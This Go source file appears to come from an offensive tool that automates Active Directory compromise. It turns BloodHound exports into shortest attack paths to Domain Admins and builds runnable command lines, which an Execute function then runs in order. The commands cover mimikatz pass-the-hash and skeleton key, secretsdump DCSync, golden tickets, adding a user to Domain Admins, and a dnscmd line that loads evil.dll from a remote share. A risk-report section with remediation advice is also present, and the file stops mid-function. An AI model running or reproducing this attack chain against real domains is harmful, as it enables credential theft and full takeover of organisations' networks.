package adpath

import (
	"compress/gzip"
	"container/heap"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"math"
	"sort"
	"strings"
	"sync"
	"time"

	"github.com/BaaRai/NeuroArtex/execx"
)

// ────────────────────────────────────────────────────────────────────
// Types
// ────────────────────────────────────────────────────────────────────

type NodeType string

const (
	NodeUser         NodeType = "user"
	NodeComputer     NodeType = "computer"
	NodeGroup        NodeType = "group"
	NodeDomain       NodeType = "domain"
	NodeOU           NodeType = "ou"
	NodeGPO          NodeType = "gpo"
	NodeCertTemplate NodeType = "cert_template"
	NodeContainer    NodeType = "container"
)

type ADNode struct {
	Name       string         `json:"name"`
	Type       NodeType       `json:"type"`
	SID        string         `json:"sid"`
	DN         string         `json:"dn"`
	Properties map[string]any `json:"properties"`
}

type ADEdge struct {
	Source   string `json:"source"`
	Target   string `json:"target"`
	Relation string `json:"relation"`
}

type Technique string

const (
	TechKerberoast              Technique = "kerberoast"
	TechASREPRoast              Technique = "asreproast"
	TechDCSync                  Technique = "dcsync"
	TechPassTheHash             Technique = "pass_the_hash"
	TechPassTheTicket           Technique = "pass_the_ticket"
	TechOverpassTheHash         Technique = "overpass_the_hash"
	TechSilverTicket            Technique = "silver_ticket"
	TechGoldenTicket            Technique = "golden_ticket"
	TechSkeletonKey             Technique = "skeleton_key"
	TechShadowCredentials       Technique = "shadow_credentials"
	TechRBCDAbuse               Technique = "rbcd_abuse"
	TechConstrainedDelegation   Technique = "constrained_delegation"
	TechUnconstrainedDelegation Technique = "unconstrained_delegation"
	TechADCSESC1                Technique = "adcs_esc1"
	TechADCSESC2                Technique = "adcs_esc2"
	TechADCSESC3                Technique = "adcs_esc3"
	TechADCSESC4                Technique = "adcs_esc4"
	TechADCSESC5                Technique = "adcs_esc5"
	TechADCSESC6                Technique = "adcs_esc6"
	TechADCSESC7                Technique = "adcs_esc7"
	TechADCSESC8                Technique = "adcs_esc8"
	TechADCSESC9                Technique = "adcs_esc9"
	TechADCSESC10               Technique = "adcs_esc10"
	TechADCSESC11               Technique = "adcs_esc11"
	TechADCSESC12               Technique = "adcs_esc12"
	TechADCSESC13               Technique = "adcs_esc13"
	TechGPOAbuse                Technique = "gpo_abuse"
	TechACLAbuse                Technique = "acl_abuse"
	TechDNSAdmins               Technique = "dnsadmins"
	TechPrintSpooler            Technique = "print_spooler"
	TechPetitPotam              Technique = "petit_potam"
	TechCoerce                  Technique = "coerce"
	TechForceChangePassword     Technique = "force_change_password"
	TechAddMember               Technique = "add_member"
	TechGenericAll              Technique = "generic_all"
	TechWriteDACL               Technique = "write_dacl"
	TechWriteOwner              Technique = "write_owner"
)

type PathStep struct {
	Source    ADNode    `json:"source"`
	Target    ADNode    `json:"target"`
	Technique Technique `json:"technique"`
	Tool      string    `json:"tool"`
	Cost      int       `json:"cost"`
	MitreID   string    `json:"mitre_id"`
}

type AttackPath struct {
	Steps              []PathStep `json:"steps"`
	TotalCost          int        `json:"total_cost"`
	SuccessProbability float64    `json:"success_probability"`
	MitreTechniques    []string   `json:"mitre_techniques"`
	RequiredTools      []string   `json:"required_tools"`
	EstimatedTime      string     `json:"estimated_time"`
}

type StepStatus string

const (
	StepPending   StepStatus = "pending"
	StepRunning   StepStatus = "running"
	StepCompleted StepStatus = "completed"
	StepFailed    StepStatus = "failed"
	StepSkipped   StepStatus = "skipped"
)

type StepResult struct {
	Step       PathStep   `json:"step"`
	Status     StepStatus `json:"status"`
	Output     string     `json:"output"`
	CredsFound int        `json:"creds_found"`
	StartedAt  time.Time  `json:"started_at"`
	FinishedAt time.Time  `json:"finished_at"`
}

type ExecutionResult struct {
	Path          *AttackPath   `json:"path"`
	StepResults   []StepResult  `json:"step_results"`
	Success       bool          `json:"success"`
	ReachedTarget bool          `json:"reached_target"`
	TotalTime     time.Duration `json:"total_time"`
}

type DelegationType string

const (
	DelegationUnconstrained DelegationType = "unconstrained"
	DelegationConstrained   DelegationType = "constrained"
	DelegationRBCD          DelegationType = "rbcd"
)

type DelegationInfo struct {
	Node           ADNode         `json:"node"`
	Type           DelegationType `json:"type"`
	AllowedTargets []string       `json:"allowed_targets"`
	Protocol       string         `json:"protocol"`
}

type ADCSVuln string

type ADCSInfo struct {
	TemplateName         string     `json:"template_name"`
	Vulnerabilities      []ADCSVuln `json:"vulnerabilities"`
	EnrollmentRights     []string   `json:"enrollment_rights"`
	EKUs                 []string   `json:"ekus"`
	SuppliesSAN          bool       `json:"supplies_san"`
	RequiresApproval     bool       `json:"requires_approval"`
	AuthorizedSignatures int        `json:"authorized_signatures"`
	CAName               string     `json:"ca_name"`
}

type GPOAbuse struct {
	GPO        ADNode   `json:"gpo"`
	LinkedTo   []string `json:"linked_to"`
	Permission string   `json:"permission"`
	Abusable   bool     `json:"abusable"`
	Impact     string   `json:"impact"`
}

type RiskLevel string

const (
	RiskCritical RiskLevel = "critical"
	RiskHigh     RiskLevel = "high"
	RiskMedium   RiskLevel = "medium"
	RiskLow      RiskLevel = "low"
)

type ADRiskReport struct {
	OverallScore        float64       `json:"overall_score"`
	RiskLevel           RiskLevel     `json:"risk_level"`
	PathsToDA           int           `json:"paths_to_da"`
	ShortestPathCost    int           `json:"shortest_path_cost"`
	Kerberoastable      int           `json:"kerberoastable"`
	ASREPRoastable      int           `json:"asreproastable"`
	DelegationIssues    int           `json:"delegation_issues"`
	ADCSVulnerabilities int           `json:"adcs_vulnerabilities"`
	GPOIssues           int           `json:"gpo_issues"`
	ShadowCredTargets   int           `json:"shadow_cred_targets"`
	ACLIssues           int           `json:"acl_issues"`
	Findings            []RiskFinding `json:"findings"`
	GeneratedAt         time.Time     `json:"generated_at"`
}

type RiskFinding struct {
	Title       string    `json:"title"`
	Description string    `json:"description"`
	Severity    RiskLevel `json:"severity"`
	Nodes       []string  `json:"nodes"`
	Remediation string    `json:"remediation"`
}

// ────────────────────────────────────────────────────────────────────
// BloodHound import types
// ────────────────────────────────────────────────────────────────────

type bhExport struct {
	Users         []bhObject `json:"users"`
	Computers     []bhObject `json:"computers"`
	Groups        []bhObject `json:"groups"`
	Domains       []bhObject `json:"domains"`
	OUs           []bhObject `json:"ous"`
	GPOs          []bhObject `json:"gpos"`
	CertTemplates []bhObject `json:"certtemplates"`
	Containers    []bhObject `json:"containers"`
	Relationships []bhRel    `json:"relationships"`
}

type bhObject struct {
	Name       string         `json:"name"`
	ObjectID   string         `json:"objectid"`
	DN         string         `json:"dn"`
	Properties map[string]any `json:"properties"`
}

type bhRel struct {
	Source string `json:"source"`
	Target string `json:"target"`
	Type   string `json:"type"`
}

// ────────────────────────────────────────────────────────────────────
// Edge relation constants
// ────────────────────────────────────────────────────────────────────

var edgeRelations = []string{
	"MemberOf", "HasSession", "AdminTo", "CanRDP", "CanPSRemote",
	"ExecuteDCOM", "AllowedToDelegate", "AllowedToAct",
	"GenericAll", "GenericWrite", "WriteDACL", "WriteOwner",
	"ForceChangePassword", "AddMember", "AddSelf", "AddAllowedToAct",
	"ReadLAPSPassword", "ReadGMSAPassword", "Contains", "GPLink",
	"Owns", "GetChanges", "GetChangesAll", "GetChangesInFilteredSet",
	"DCSync", "SyncLAPSPassword", "HasSIDHistory", "TrustedBy",
	"Enroll", "ManageCA", "ManageCertificates", "WritePKIEnrollmentFlag",
	"WritePKINameFlag", "WriteOwnerOfCertTemplate",
}

// techniqueMeta maps techniques to their cost, MITRE ID, and default tool.
var techniqueMeta = map[Technique]struct {
	Cost    int
	MitreID string
	Tool    string
}{
	TechKerberoast:              {2, "T1558.003", "rubeus"},
	TechASREPRoast:              {2, "T1558.004", "rubeus"},
	TechDCSync:                  {8, "T1003.006", "mimikatz"},
	TechPassTheHash:             {4, "T1550.002", "mimikatz"},
	TechPassTheTicket:           {4, "T1550.003", "rubeus"},
	TechOverpassTheHash:         {5, "T1550.002", "rubeus"},
	TechSilverTicket:            {6, "T1558.002", "ticketer"},
	TechGoldenTicket:            {9, "T1558.001", "ticketer"},
	TechSkeletonKey:             {9, "T1556.001", "mimikatz"},
	TechShadowCredentials:       {5, "T1556.005", "whisker"},
	TechRBCDAbuse:               {5, "T1134.001", "rbcd_tools"},
	TechConstrainedDelegation:   {5, "T1134.001", "rubeus"},
	TechUnconstrainedDelegation: {4, "T1134.001", "rubeus"},
	TechADCSESC1:                {4, "T1649", "certipy"},
	TechADCSESC2:                {4, "T1649", "certipy"},
	TechADCSESC3:                {5, "T1649", "certipy"},
	TechADCSESC4:                {5, "T1649", "certipy"},
	TechADCSESC5:                {6, "T1649", "certipy"},
	TechADCSESC6:                {4, "T1649", "certipy"},
	TechADCSESC7:                {6, "T1649", "certipy"},
	TechADCSESC8:                {3, "T1649", "certipy"},
	TechADCSESC9:                {5, "T1649", "certipy"},
	TechADCSESC10:               {5, "T1649", "certipy"},
	TechADCSESC11:               {5, "T1649", "certipy"},
	TechADCSESC12:               {6, "T1649", "certipy"},
	TechADCSESC13:               {6, "T1649", "certipy"},
	TechGPOAbuse:                {5, "T1484.001", "sharphound"},
	TechACLAbuse:                {4, "T1222.001", "powerview"},
	TechDNSAdmins:               {6, "T1557.001", "dnscmd"},
	TechPrintSpooler:            {3, "T1557.001", "printerbug"},
	TechPetitPotam:              {3, "T1557.001", "petitpotam"},
	TechCoerce:                  {3, "T1557.001", "coercer"},
	TechForceChangePassword:     {3, "T1098", "net_rpc"},
	TechAddMember:               {3, "T1098", "net_rpc"},
	TechGenericAll:              {3, "T1222.001", "powerview"},
	TechWriteDACL:               {4, "T1222.001", "powerview"},
	TechWriteOwner:              {4, "T1222.001", "powerview"},
}

// relationToTechnique maps BH edge relations to attack techniques.
var relationToTechnique = map[string]Technique{
	"GenericAll":          TechGenericAll,
	"GenericWrite":        TechACLAbuse,
	"WriteDACL":           TechWriteDACL,
	"WriteOwner":          TechWriteOwner,
	"ForceChangePassword": TechForceChangePassword,
	"AddMember":           TechAddMember,
	"AddSelf":             TechAddMember,
	"AdminTo":             TechPassTheHash,
	"HasSession":          TechPassTheHash,
	"CanRDP":              TechPassTheHash,
	"CanPSRemote":         TechPassTheHash,
	"ExecuteDCOM":         TechPassTheHash,
	"AllowedToDelegate":   TechConstrainedDelegation,
	"AllowedToAct":        TechRBCDAbuse,
	"AddAllowedToAct":     TechRBCDAbuse,
	"DCSync":              TechDCSync,
	"GetChanges":          TechDCSync,
	"GetChangesAll":       TechDCSync,
	"Owns":                TechWriteOwner,
	"Enroll":              TechADCSESC1,
	"ManageCA":            TechADCSESC7,
	"ManageCertificates":  TechADCSESC7,
	"ReadLAPSPassword":    TechACLAbuse,
	"ReadGMSAPassword":    TechACLAbuse,
}

// ────────────────────────────────────────────────────────────────────
// Dijkstra helpers
// ────────────────────────────────────────────────────────────────────

type pqItem struct {
	node string
	cost int
	idx  int
}

type priorityQueue []*pqItem

func (pq priorityQueue) Len() int           { return len(pq) }
func (pq priorityQueue) Less(i, j int) bool { return pq[i].cost < pq[j].cost }
func (pq priorityQueue) Swap(i, j int) {
	pq[i], pq[j] = pq[j], pq[i]
	pq[i].idx = i
	pq[j].idx = j
}
func (pq *priorityQueue) Push(x any) {
	item := x.(*pqItem)
	item.idx = len(*pq)
	*pq = append(*pq, item)
}
func (pq *priorityQueue) Pop() any {
	old := *pq
	n := len(old)
	item := old[n-1]
	old[n-1] = nil
	item.idx = -1
	*pq = old[:n-1]
	return item
}

// ────────────────────────────────────────────────────────────────────
// ADPathEngine
// ────────────────────────────────────────────────────────────────────

type ADPathEngine struct {
	mu    sync.RWMutex
	nodes map[string]*ADNode
	edges []ADEdge
	adj   map[string][]adjEntry
}

type adjEntry struct {
	target    string
	relation  string
	technique Technique
	cost      int
}

func New() *ADPathEngine {
	return &ADPathEngine{
		nodes: make(map[string]*ADNode),
		adj:   make(map[string][]adjEntry),
	}
}

// IngestBloodHound parses a BloodHound JSON export (or gzip-compressed JSON).
func (e *ADPathEngine) IngestBloodHound(data []byte) error {
	raw := data

	// Try gzip decompression first.
	if len(data) > 2 && data[0] == 0x1f && data[1] == 0x8b {
		r, err := gzip.NewReader(strings.NewReader(string(data)))
		if err == nil {
			decompressed, err2 := io.ReadAll(r)
			_ = r.Close()
			if err2 == nil {
				raw = decompressed
			}
		}
	}

	var export bhExport
	if err := json.Unmarshal(raw, &export); err != nil {
		return fmt.Errorf("parse bloodhound export: %w", err)
	}

	e.mu.Lock()
	defer e.mu.Unlock()

	addNodes := func(objs []bhObject, nt NodeType) {
		for _, o := range objs {
			node := &ADNode{
				Name:       o.Name,
				Type:       nt,
				SID:        o.ObjectID,
				DN:         o.DN,
				Properties: o.Properties,
			}
			e.nodes[o.ObjectID] = node
			if o.Name != "" {
				e.nodes[o.Name] = node
			}
		}
	}

	addNodes(export.Users, NodeUser)
	addNodes(export.Computers, NodeComputer)
	addNodes(export.Groups, NodeGroup)
	addNodes(export.Domains, NodeDomain)
	addNodes(export.OUs, NodeOU)
	addNodes(export.GPOs, NodeGPO)
	addNodes(export.CertTemplates, NodeCertTemplate)
	addNodes(export.Containers, NodeContainer)

	for _, r := range export.Relationships {
		edge := ADEdge{Source: r.Source, Target: r.Target, Relation: r.Type}
		e.edges = append(e.edges, edge)

		tech, ok := relationToTechnique[r.Type]
		if !ok {
			tech = TechACLAbuse
		}
		meta := techniqueMeta[tech]
		e.adj[r.Source] = append(e.adj[r.Source], adjEntry{
			target:    r.Target,
			relation:  r.Type,
			technique: tech,
			cost:      meta.Cost,
		})
	}

	return nil
}

// ComputePaths returns up to 5 shortest attack paths from source to target.
func (e *ADPathEngine) ComputePaths(source, target string) []AttackPath {
	e.mu.RLock()
	defer e.mu.RUnlock()

	var paths []AttackPath
	for i := 0; i < 5; i++ {
		path := e.dijkstra(source, target, paths)
		if path == nil {
			break
		}
		paths = append(paths, *path)
	}
	return paths
}

func (e *ADPathEngine) dijkstra(source, target string, exclude []AttackPath) *AttackPath {
	dist := make(map[string]int)
	prev := make(map[string]string)
	prevEdge := make(map[string]adjEntry)

	dist[source] = 0
	pq := &priorityQueue{&pqItem{node: source, cost: 0}}
	heap.Init(pq)

	for pq.Len() > 0 {
		cur := heap.Pop(pq).(*pqItem)
		if cur.cost > dist[cur.node] {
			continue
		}
		if cur.node == target {
			break
		}
		for _, ae := range e.adj[cur.node] {
			nc := cur.cost + ae.cost
			if old, ok := dist[ae.target]; !ok || nc < old {
				dist[ae.target] = nc
				prev[ae.target] = cur.node
				prevEdge[ae.target] = ae
				heap.Push(pq, &pqItem{node: ae.target, cost: nc})
			}
		}
	}

	if _, ok := dist[target]; !ok {
		return nil
	}

	var steps []PathStep
	mitreSet := make(map[string]bool)
	toolSet := make(map[string]bool)
	cur := target
	for cur != source {
		p := prev[cur]
		ae := prevEdge[cur]
		meta := techniqueMeta[ae.technique]
		srcNode := e.resolveNode(p)
		tgtNode := e.resolveNode(cur)
		steps = append([]PathStep{{
			Source:    srcNode,
			Target:    tgtNode,
			Technique: ae.technique,
			Tool:      meta.Tool,
			Cost:      ae.cost,
			MitreID:   meta.MitreID,
		}}, steps...)
		mitreSet[meta.MitreID] = true
		toolSet[meta.Tool] = true
		cur = p
	}

	if e.isDuplicate(steps, exclude) {
		return nil
	}

	var mitreList, toolList []string
	for m := range mitreSet {
		mitreList = append(mitreList, m)
	}
	for t := range toolSet {
		toolList = append(toolList, t)
	}
	sort.Strings(mitreList)
	sort.Strings(toolList)

	total := dist[target]
	prob := math.Max(0.1, 1.0-float64(total)*0.05)
	est := fmt.Sprintf("%dm", total*3)

	return &AttackPath{
		Steps:              steps,
		TotalCost:          total,
		SuccessProbability: prob,
		MitreTechniques:    mitreList,
		RequiredTools:      toolList,
		EstimatedTime:      est,
	}
}

func (e *ADPathEngine) isDuplicate(steps []PathStep, existing []AttackPath) bool {
	for _, ep := range existing {
		if len(ep.Steps) != len(steps) {
			continue
		}
		same := true
		for i := range steps {
			if steps[i].Source.SID != ep.Steps[i].Source.SID || steps[i].Target.SID != ep.Steps[i].Target.SID {
				same = false
				break
			}
		}
		if same {
			return true
		}
	}
	return false
}

func (e *ADPathEngine) resolveNode(id string) ADNode {
	if n, ok := e.nodes[id]; ok {
		return *n
	}
	return ADNode{Name: id, SID: id}
}

// ShortestToDA returns the shortest attack path to any Domain Admin group member.
func (e *ADPathEngine) ShortestToDA() *AttackPath {
	e.mu.RLock()
	defer e.mu.RUnlock()

	var daNodes []string
	for id, n := range e.nodes {
		if n.Type == NodeGroup && (strings.Contains(strings.ToUpper(n.Name), "DOMAIN ADMINS") ||
			strings.HasSuffix(n.SID, "-512")) {
			daNodes = append(daNodes, id)
		}
	}

	var best *AttackPath
	for src := range e.nodes {
		if e.nodes[src].Type != NodeUser {
			continue
		}
		for _, da := range daNodes {
			paths := e.ComputePaths(src, da)
			if len(paths) > 0 && (best == nil || paths[0].TotalCost < best.TotalCost) {
				p := paths[0]
				best = &p
			}
		}
	}
	return best
}

// ShortestToDC returns the shortest path to a Domain Controller.
func (e *ADPathEngine) ShortestToDC() *AttackPath {
	e.mu.RLock()
	defer e.mu.RUnlock()

	var dcNodes []string
	for id, n := range e.nodes {
		if n.Type == NodeComputer {
			if props := n.Properties; props != nil {
				if dc, _ := props["isdc"].(bool); dc {
					dcNodes = append(dcNodes, id)
				}
			}
		}
	}

	var best *AttackPath
	for src := range e.nodes {
		if e.nodes[src].Type != NodeUser {
			continue
		}
		for _, dc := range dcNodes {
			paths := e.ComputePaths(src, dc)
			if len(paths) > 0 && (best == nil || paths[0].TotalCost < best.TotalCost) {
				p := paths[0]
				best = &p
			}
		}
	}
	return best
}

// ExecutionConfig carries the operator-supplied context needed to turn a
// PathStep into a runnable command (domain, credentials, restricted admin).
type ExecutionConfig struct {
	Domain   string `json:"domain"`
	Username string `json:"username"`
	Hash     string `json:"hash,omitempty"`
	Password string `json:"password,omitempty"`
	Ticket   string `json:"ticket,omitempty"`
	Restrict bool   `json:"restrict,omitempty"`
}

// MitreID returns the MITRE ATT&CK technique id for t, or "" when unknown.
func MitreID(t Technique) string {
	if meta, ok := techniqueMeta[t]; ok {
		return meta.MitreID
	}
	return ""
}

// stepCommand builds a runnable command for a PathStep. It returns false when
// the technique has no command template, in which case the step is skipped.
func stepCommand(step PathStep, cfg ExecutionConfig) (string, bool) {
	src := step.Source.Name
	tgt := step.Target.Name
	user := cfg.Username
	domain := cfg.Domain
	hash := cfg.Hash
	pass := cfg.Password
	if src == "" {
		src = step.Source.DN
	}
	if tgt == "" {
		tgt = step.Target.DN
	}

	// cred renders a username credential pair for impacket-style tools.
	cred := func() string {
		if hash != "" {
			return strings.TrimSuffix(domain, ".") + "/" + user + " -hashes :" + hash
		}
		return strings.TrimSuffix(domain, ".") + "/" + user + ":" + pass
	}

	switch step.Technique {
	case TechKerberoast:
		return "rubeus kerberoast /nowrap", true
	case TechASREPRoast:
		return "rubeus asreproast /nowrap", true
	case TechDCSync:
		return "secretsdump " + cred() + "@" + tgt + " -just-dc -just-dc-ntlm", true
	case TechPassTheHash:
		restrict := ""
		if cfg.Restrict {
			restrict = "/restrict "
		}
		return "mimikatz \"sekurlsa::pth /user:" + user + " /domain:" + domain + " /ntlm:" + hash + " " + restrict + "/run:cmd.exe\"", true
	case TechPassTheTicket:
		return "rubeus ptt /ticket:" + cfg.Ticket, true
	case TechOverpassTheHash:
		return "rubeus asktgt /user:" + user + " /rc4:" + hash + " /ptt", true
	case TechSilverTicket:
		return "ticketer -domain " + domain + " -user " + user + " -domain-sid S-1-5-21-0-0-0 -nthash " + hash, true
	case TechGoldenTicket:
		return "ticketer -domain " + domain + " -user " + user + " -aes-key " + hash, true
	case TechSkeletonKey:
		return "mimikatz \"privilege::debug misc::skeleton\"", true
	case TechShadowCredentials:
		return "pywhisker -d " + domain + " -u " + user + " -p '" + pass + "' --target " + src + " --action add", true
	case TechRBCDAbuse:
		return "rbcd.py -action write -delegate-from '" + src + "$' -delegate-to '" + tgt + "$' '" + cred() + ":" + pass + "'", true
	case TechConstrainedDelegation:
		return "rubeus s4u /user:'" + src + "$' /rc4:" + hash + " /impersonateuser:Administrator /msdsspn:cifs/" + tgt + " /ptt", true
	case TechUnconstrainedDelegation:
		return "coercer coerce -u " + user + " -p '" + pass + "' -d " + domain + " -t " + tgt + " -l " + src, true
	case TechADCSESC1, TechADCSESC2, TechADCSESC3, TechADCSESC4,
		TechADCSESC5, TechADCSESC6, TechADCSESC7, TechADCSESC8,
		TechADCSESC9, TechADCSESC10, TechADCSESC11, TechADCSESC12, TechADCSESC13:
		return "certipy find -u " + user + "@" + domain + " -p '" + pass + "' -dc-ip " + tgt + " -vulnerable -stdout", true
	case TechGPOAbuse:
		return "SharpGPOAbuse.exe --AddLocalAdmin --UserAccount " + user + " --GPOName " + src, true
	case TechACLAbuse:
		return "dacledit.py -action write -principal " + src + " -target " + tgt + " -ace-desc FullControl '" + cred() + ":" + pass + "'", true
	case TechDNSAdmins:
		return "dnscmd " + tgt + " /config /serverlevelplugindll \\\\" + src + "\\evil.dll", true
	case TechPrintSpooler:
		return "printerbug.py " + domain + "/" + user + ":'" + pass + "'@" + src + " " + tgt, true
	case TechPetitPotam:
		return "python3 PetitPotam.py " + src + " " + tgt, true
	case TechCoerce:
		return "coercer coerce -u " + user + " -p '" + pass + "' -d " + domain + " -t " + tgt + " -l " + src, true
	case TechForceChangePassword:
		return "net rpc password " + tgt + " 'NewPass!123' -U " + domain + "/" + user + "%'" + pass + "' -S " + tgt, true
	case TechAddMember:
		return "net rpc group addmem \"Domain Admins\" " + tgt + " -U " + domain + "/" + user + "%'" + pass + "' -S " + tgt, true
	case TechGenericAll:
		return "addcomputer.py -computer-name '" + src + "$' -computer-pass 'NewPass!123' -dc-ip " + tgt + " '" + cred() + ":" + pass + "'", true
	case TechWriteDACL:
		return "dacledit.py -action write -principal " + src + " -target " + tgt + " -ace-desc FullControl '" + cred() + ":" + pass + "'", true
	case TechWriteOwner:
		return "owneredit.py -action write -target " + tgt + " -new-owner " + src + " '" + cred() + ":" + pass + "'", true
	default:
		return "", false
	}
}

// Execute runs an attack path, dispatching each step's command to exec and
// recording the real output, exit code and status. It stops at the first
// failing step and skips the rest, since each step depends on the previous.
func (e *ADPathEngine) Execute(ctx context.Context, path *AttackPath, cfg ExecutionConfig, exec execx.Executor) (*ExecutionResult, error) {
	if path == nil || len(path.Steps) == 0 {
		return nil, fmt.Errorf("empty attack path")
	}
	if exec == nil {
		return nil, fmt.Errorf("no executor configured")
	}

	start := time.Now()
	var results []StepResult
	reached := false

	for i, step := range path.Steps {
		sr := StepResult{
			Step:      step,
			Status:    StepRunning,
			StartedAt: time.Now(),
		}

		command, ok := stepCommand(step, cfg)
		if !ok {
			sr.Status = StepSkipped
			sr.Output = fmt.Sprintf("no command template for technique %s", step.Technique)
			sr.FinishedAt = time.Now()
			results = append(results, sr)
			break
		}

		sr.Output = command
		out, code, err := exec.Execute(ctx, command)
		sr.Output = out
		if code < 0 && err == nil {
			err = fmt.Errorf("exit code %d", code)
			code = 0
		}

		switch {
		case err != nil:
			sr.Status = StepFailed
		case code == 0:
			sr.Status = StepCompleted
		default:
			sr.Status = StepFailed
			sr.Output = fmt.Sprintf("%s\nexit code %d", out, code)
		}
		sr.FinishedAt = time.Now()
		results = append(results, sr)

		if sr.Status != StepCompleted {
			for _, rest := range path.Steps[i+1:] {
				results = append(results, StepResult{
					Step:       rest,
					Status:     StepSkipped,
					Output:     "skipped: previous step failed",
					StartedAt:  time.Now(),
					FinishedAt: time.Now(),
				})
			}
			break
		}
		if i == len(path.Steps)-1 {
			reached = true
		}
	}

	return &ExecutionResult{
		Path:          path,
		StepResults:   results,
		Success:       reached,
		ReachedTarget: reached,
		TotalTime:     time.Since(start),
	}, nil
}

// GetNodes returns all discovered AD objects.
func (e *ADPathEngine) GetNodes() []ADNode {
	e.mu.RLock()
	defer e.mu.RUnlock()
	seen := make(map[string]bool)
	var out []ADNode
	for _, n := range e.nodes {
		if seen[n.SID] {
			continue
		}
		seen[n.SID] = true
		out = append(out, *n)
	}
	return out
}

// GetEdges returns all relationships.
func (e *ADPathEngine) GetEdges() []ADEdge {
	e.mu.RLock()
	defer e.mu.RUnlock()
	out := make([]ADEdge, len(e.edges))
	copy(out, e.edges)
	return out
}

// FindKerberoastable returns users with SPNs set.
func (e *ADPathEngine) FindKerberoastable() []ADNode {
	e.mu.RLock()
	defer e.mu.RUnlock()
	var out []ADNode
	for _, n := range e.nodes {
		if n.Type != NodeUser {
			continue
		}
		if spns, ok := n.Properties["serviceprincipalnames"]; ok {
			if arr, ok2 := spns.([]any); ok2 && len(arr) > 0 {
				out = append(out, *n)
			}
		}
		if hasspn, ok := n.Properties["hasspn"].(bool); ok && hasspn {
			out = append(out, *n)
		}
	}
	return out
}

// FindASREPRoastable returns users without Kerberos pre-auth.
func (e *ADPathEngine) FindASREPRoastable() []ADNode {
	e.mu.RLock()
	defer e.mu.RUnlock()
	var out []ADNode
	for _, n := range e.nodes {
		if n.Type != NodeUser {
			continue
		}
		if noPreauth, ok := n.Properties["dontreqpreauth"].(bool); ok && noPreauth {
			out = append(out, *n)
		}
	}
	return out
}

// FindDelegation returns nodes with delegation configured.
func (e *ADPathEngine) FindDelegation() []DelegationInfo {
	e.mu.RLock()
	defer e.mu.RUnlock()
	var out []DelegationInfo
	for _, n := range e.nodes {
		if n.Type != NodeComputer && n.Type != NodeUser {
			continue
		}
		if uc, ok := n.Properties["unconstraineddelegation"].(bool); ok && uc {
			out = append(out, DelegationInfo{Node: *n, Type: DelegationUnconstrained})
		}
		if targets, ok := n.Properties["allowedtodelegate"].([]any); ok && len(targets) > 0 {
			var ts []string
			for _, t := range targets {
				if s, ok2 := t.(string); ok2 {
					ts = append(ts, s)
				}
			}
			out = append(out, DelegationInfo{Node: *n, Type: DelegationConstrained, AllowedTargets: ts})
		}
	}

	for _, edge := range e.edges {
		if edge.Relation == "AllowedToAct" || edge.Relation == "AddAllowedToAct" {
			if n, ok := e.nodes[edge.Target]; ok {
				out = append(out, DelegationInfo{Node: *n, Type: DelegationRBCD, AllowedTargets: []string{edge.Source}})
			}
		}
	}
	return out
}

// FindADCS returns certificate template vulnerabilities.
func (e *ADPathEngine) FindADCS() []ADCSInfo {
	e.mu.RLock()
	defer e.mu.RUnlock()
	var out []ADCSInfo
	for _, n := range e.nodes {
		if n.Type != NodeCertTemplate {
			continue
		}
		info := ADCSInfo{TemplateName: n.Name}
		if ekus, ok := n.Properties["ekus"].([]any); ok {
			for _, ek := range ekus {
				if s, ok2 := ek.(string); ok2 {
					info.EKUs = append(info.EKUs, s)
				}
			}
		}
		if san, ok := n.Properties["enrolleesuppliessubject"].(bool); ok && san {
			info.SuppliesSAN = san
		}
		if approval, ok := n.Properties["requiresmanagerapproval"].(bool); ok {
			info.RequiresApproval = approval
		}

		var vulns []ADCSVuln
		if info.SuppliesSAN && !info.RequiresApproval {
			vulns = append(vulns, "ESC1")
		}
		hasAnyPurpose := false
		for _, eku := range info.EKUs {
			if eku == "2.5.29.37.0" || strings.Contains(eku, "Any Purpose") {
				hasAnyPurpose = true
			}
		}
		if hasAnyPurpose {
			vulns = append(vulns, "ESC2")
		}
		for _, eku := range info.EKUs {
			if strings.Contains(eku, "1.3.6.1.4.1.311.20.2.1") {
				vulns = append(vulns, "ESC3")
			}
		}
		if len(vulns) > 0 {
			info.Vulnerabilities = vulns
			out = append(out, info)
		}
	}
	return out
}

// FindGPOAbuse returns GPOs with exploitable permissions.
func (e *ADPathEngine) FindGPOAbuse() []GPOAbuse {
	e.mu.RLock()
	defer e.mu.RUnlock()
	var out []GPOAbuse
	for _, edge := range e.edges {
		targetNode, ok := e.nodes[edge.Target]
		if !ok || targetNode.Type != NodeGPO {
			continue
		}
		if edge.Relation == "GenericAll" || edge.Relation == "GenericWrite" ||
			edge.Relation == "WriteDACL" || edge.Relation == "WriteOwner" ||
			edge.Relation == "Owns" {
			var linked []string
			for _, e2 := range e.edges {
				if e2.Source == edge.Target && e2.Relation == "GPLink" {
					linked = append(linked, e2.Target)
				}
			}
			out = append(out, GPOAbuse{
				GPO:        *targetNode,
				LinkedTo:   linked,
				Permission: edge.Relation,
				Abusable:   true,
				Impact:     "Code execution on linked OUs/domains",
			})
		}
	}
	return out
}

// FindShadowCredentials returns nodes where msDS-KeyCredentialLink is writable.
func (e *ADPathEngine) FindShadowCredentials() []ADNode {
	e.mu.RLock()
	defer e.mu.RUnlock()
	var out []ADNode
	for _, edge := range e.edges {
		if edge.Relation == "GenericWrite" || edge.Relation == "GenericAll" || edge.Relation == "WriteOwner" {
			if n, ok := e.nodes[edge.Target]; ok && (n.Type == NodeUser || n.Type == NodeComputer) {
				out = append(out, *n)
			}
		}
	}
	return out
}

// ScoreRisk computes an overall AD security risk score.
func (e *ADPathEngine) ScoreRisk() *ADRiskReport {
	kerberoastable := e.FindKerberoastable()
	asreproastable := e.FindASREPRoastable()
	delegation := e.FindDelegation()
	adcs := e.FindADCS()
	gpoAbuse := e.FindGPOAbuse()
	shadowCreds := e.FindShadowCredentials()

	pathsToDA := e.ComputePaths("", "")
	daPath := e.ShortestToDA()
	shortestCost := 0
	if daPath != nil {
		shortestCost = daPath.TotalCost
	}

	var findings []RiskFinding
	if len(kerberoastable) > 0 {
		names := make([]string, 0, len(kerberoastable))
		for _, n := range kerberoastable {
			names = append(names, n.Name)
		}
		findings = append(findings, RiskFinding{
			Title:       "Kerberoastable accounts",
			Description: fmt.Sprintf("%d accounts with SPNs vulnerable to offline cracking", len(kerberoastable)),
			Severity:    RiskHigh,
			Nodes:       names,
			Remediation: "Use managed service accounts or strong 25+ character passwords for SPN accounts",
		})
	}
	if len(asreproastable) > 0 {
		names := make([]string, 0, len(asreproastable))
		for _, n := range asreproastable {
			names = append(names, n.Name)
		}
		findings = append(findings, RiskFinding{
